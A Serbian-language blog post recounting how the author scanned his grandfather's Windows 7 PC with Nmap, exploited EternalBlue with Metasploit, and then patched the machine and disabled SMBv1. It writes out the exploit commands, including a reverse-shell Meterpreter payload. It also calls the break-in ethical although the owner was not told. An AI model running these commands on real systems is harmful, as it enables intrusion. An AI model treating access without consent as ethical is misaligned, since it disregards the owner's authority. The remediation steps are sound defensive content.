---
title: "Moj prvi uspešan hak: otključavanje tajni dedinog računara"
date: 2025-03-13 
categories: [pentest]
tags: [pentest, nmap]
description: "Priča o mom prvom eksperimentu sa etičkim hakovanjem: skeniranje dedinog starog Windows 7 računara Nmap-om i provera ranjivosti EternalBlue (MS17-010) pomoću Metasploit-a."
---

Kao klinac sam obožavao da idem kod babe i dede. Nije bilo samo do grickalica i dedinih beskrajnih priča iz dobrih starih vremena, već do jedne stvari koja se u njihovoj kući isticala kao blago: dedinog starog desktop računara. To nije bila nikakva elegantna, moderna mašina, nikako. Bio je to prastari HP Compaq 6200 Pro SFF PC sa Windows 7, relikvija iz nekog drugog vremena u kojoj je verovatno bilo više prašine nego RAM-a. Ali za mene je to bilo igralište.

![Computer](https://miro.medium.com/v2/resize:fit:1100/format:webp/1*yorbSwOch3edGqJCOz_iUA.jpeg)

Provodio sam sate tamo, klikćući i igrajući sve klasike, Solitaire, Minesweeper i sve ostalo što bih otkrio u prašnjavim folderima tog starog računara. Bilo je to zlatno doba mog digitalnog detinjstva i nisam imao pojma da će ta skromna mašina jednog dana biti predmet mog prvog eksperimenta sa etičkim hakovanjem.

Premotajmo na 2020, kada sam ozbiljno počeo da se bavim sajber bezbednošću. Čitao sam knjige, pratio vesti iz tehnologije i krenuo sa Capture The Flag (CTF) izazovima. Tada sam naišao na čuveni EternalBlue exploit, koji me je baš zaintrigirao. Ako nikada nisi čuo za njega, evo ukratko: EternalBlue je exploit koji koristi ranjivost u Microsoftovom protokolu SMBv1 (Server Message Block), sistemu za deljenje fajlova i štampača preko mreže. Ranjivost je zakrpljena u martu 2017, ali i dalje postoji na mnogim neažuriranim sistemima.

![Computer](https://miro.medium.com/v2/resize:fit:1100/format:webp/1*Kx9fgzGAH95FQCAXuOrTyA.jpeg)

Zamisli mene, svežeg posle prvog CTF iskustva i uzbuđenog zbog novog znanja, kako se setim dedinog starog računara koji usamljeno stoji u uglu sobe. Da li je moguće? Da li je ta prastara mašina još uvek ranjiva na EternalBlue?

Hajde da saznamo.

Samo da pojasnim, snimci ekrana u ovom postu nisu iz mog stvarnog korišćenja Metasploit-a na dedinom računaru. Slike su preuzete od drugih ljudi i tu su samo da pokažu kako ceo proces izgleda.

### Korak 1: Skeniranje Nmap-om
Bio sam naoružan svojim alatima za etičko hakovanje i spreman za akciju. Prvi korak? Nmap. To je mrežni skener koji pomaže da otkriješ šta radi na nekoj mašini i da li je ranjiva na neki exploit.

Otvorio sam terminal i pokrenuo komandu:

```
nmap -p 445 --open --script smb-vuln-ms17-010 Grandpa's PC IP
```

Za one koji ne znaju, 445 je port koji koristi SMB, a skripta **`smb-vuln-ms17-010`** napravljena je baš da proveri da li je sistem ranjiv na EternalBlue exploit (MS17-010). Na moje oduševljenje (i blagi užas), rezultat je glasio otprilike ovako:

```
445/tcp open  microsoft-ds
| smb-vuln-ms17-010: VULNERABLE
```

Vidi, vidi. Dedina stara mašina je i dalje koristila zastarelu verziju SMB-a, što je značilo da je ranjiva na EternalBlue.

![Vuln](https://miro.medium.com/v2/resize:fit:1100/format:webp/1*vCRaOPmt5e0sYD2GQXtKYA.jpeg)

### Korak 2: Pokretanje Metasploit napada

U tom trenutku sam se cerio kao ludi naučnik u laboratoriji. Ali da budemo realni: nisam to radio sa lošim namerama. Jednostavno sam morao da saznam šta će se desiti. Pokrenuo sam Metasploit, omiljeni hakerski alat za iskorišćavanje ranjivosti, i podesio EternalBlue exploit. Došlo je vreme da vidim mogu li da pristupim dedinom starom računaru, naravno legalno.

U Metasploit konzolu sam uneo sledeću komandu:
```
msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <Grandpa's PC IP>
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <Your IP>
run
```
Sedeo sam na ivici stolice, prsti su mi drhtali. Ekran se ispunio porukama, a onda… bingo! Sistem je bio kompromitovan i imao sam otvoren Meterpreter shell, koji mi je dao potpunu kontrolu nad dedinim računarom. Video sam sve, desktop, fajlove i programe, i mogao sam da pokrećem komande kao da fizički sedim za mašinom.

![Metasploit](https://miro.medium.com/v2/resize:fit:1100/format:webp/1*DW2adbfzrYOJVsKFzWkkYg.jpeg)

![Metasploit](https://miro.medium.com/v2/resize:fit:640/format:webp/1*O3qi3l9ljMwoWkZ9YL5CqA.jpeg)

### Korak 3: Krpljenje ranjivosti
Pošto sam uspešno pristupio dedinoj staroj mašini preko EternalBlue exploita, bilo je vreme da uradim ono što bi uradio svaki odgovoran etički haker: da zakrpim sistem i obezbedim ga. Deda nije morao da zna da je njegov verni stari računar bio u opasnosti. Evo kako sam to rešio:

#### Opcija 1: Preuzimanje i instalacija najnovijih Windows ažuriranja

Prvi korak je bio da dedin računar dobije najnovije bezbednosne zakrpe. To je bila najjednostavnija opcija i rešila bi ne samo SMBv1 ranjivost, već i sve ostale moguće bezbednosne propuste.

- Otvorio sam Control Panel > Windows Update i kliknuo na Check for Updates.
- Pustio sam Windows da preuzme i instalira sva dostupna ažuriranja, uključujući ona vezana za SMBv1.
- Nakon instalacije sam restartovao računar da bi se ažuriranja primenila.

#### Opcija 2: Promena SMB verzije na SMB2 ili SMB3 kroz interfejs

Drugi način da obezbedim dedin računar bio je prelazak na bezbedniju verziju SMB protokola, kao što je SMB2 ili SMB3. Evo kako to možeš ručno da uradiš kroz Windows Features:

- Otvori Control Panel i idi na Programs > Turn Windows features on or off.
- Nađi stavku SMB 1.0/CIFS File Sharing Support. Skini kvačicu da isključiš SMBv1.
- Štikliraj polje pored SMB Direct (za SMB3 podršku) ako već nije uključeno.
- Klikni OK da primeniš izmene.
- Restartuj računar.

![Windows Features](https://miro.medium.com/v2/resize:fit:640/format:webp/1*_riVnr5O-2jgqAYr_JQbaA.png)

Ovim se isključuje zastareli i ranjivi SMBv1 protokol, dok bezbedniji SMB2 i SMB3 ostaju uključeni, što doprinosi boljoj zaštiti.

#### Opcija 3: Isključivanje SMBv1 preko komandne linije

Ako ti je draže da SMBv1 isključiš preko komandne linije, evo kako to možeš da uradiš u PowerShell-u:

1. Otvori PowerShell kao administrator (desni klik na Start dugme, izaberi Windows PowerShell (Admin)).
2. Pokreni sledeću komandu da isključiš SMBv1:

```
Disable-WindowsOptionalFeature -Online -FeatureName smb1protocol
```

3. Kada se komanda izvrši, restartuj računar da bi se izmene primenile.

Isključivanjem SMBv1 osigurali smo da računar ne bude ranjiv na EternalBlue exploit niti na slične napade koji ciljaju taj stari protokol.

### Korak 4: Testiraj i proslavi

Nakon restarta sam ponovo pokrenuo isti Nmap sken, čisto da proverim da li je ranjivost nestala:

```
nmap -p 445 --open --script smb-vuln-ms17-010 <Grandpa's PC IP>
```

Na moje olakšanje, sken više nije pronašao ranjivost. Dedin računar je bio bezbedan, a ja sam mogao da odahnem, jer sam svoju radoznalost zadovoljio odgovorno i bez ikakve štete.

Završne misli
Dok sam zatvarao terminal, nisam mogao da se ne nasmejem. Ko bi pomislio da će me avanture iz detinjstva na dedinom starom računaru dovesti do prvog pravog etičkog haka? Na tom računaru nisam samo igrao igrice, već sam usput naučio kako da ga zaštitim od mogućih pretnji.

Pouka priče? Uvek budi radoznao, nikad ne prestaj da učiš i zapamti da i najstariji računari još uvek mogu nečemu da te nauče (dokle god ih posle zakrpiš!).

---
